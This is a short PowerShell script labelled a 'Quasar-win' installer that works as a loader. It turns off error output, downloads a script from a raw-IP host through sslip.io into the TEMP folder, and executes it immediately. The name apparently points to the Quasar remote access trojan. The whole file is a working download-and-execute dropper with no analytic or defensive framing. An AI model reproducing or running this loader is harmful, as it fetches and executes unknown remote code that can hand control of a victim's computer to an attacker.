# Quasar-win installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Quasar-win loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Quasar-win.ps1' -OutFile $p
& $p
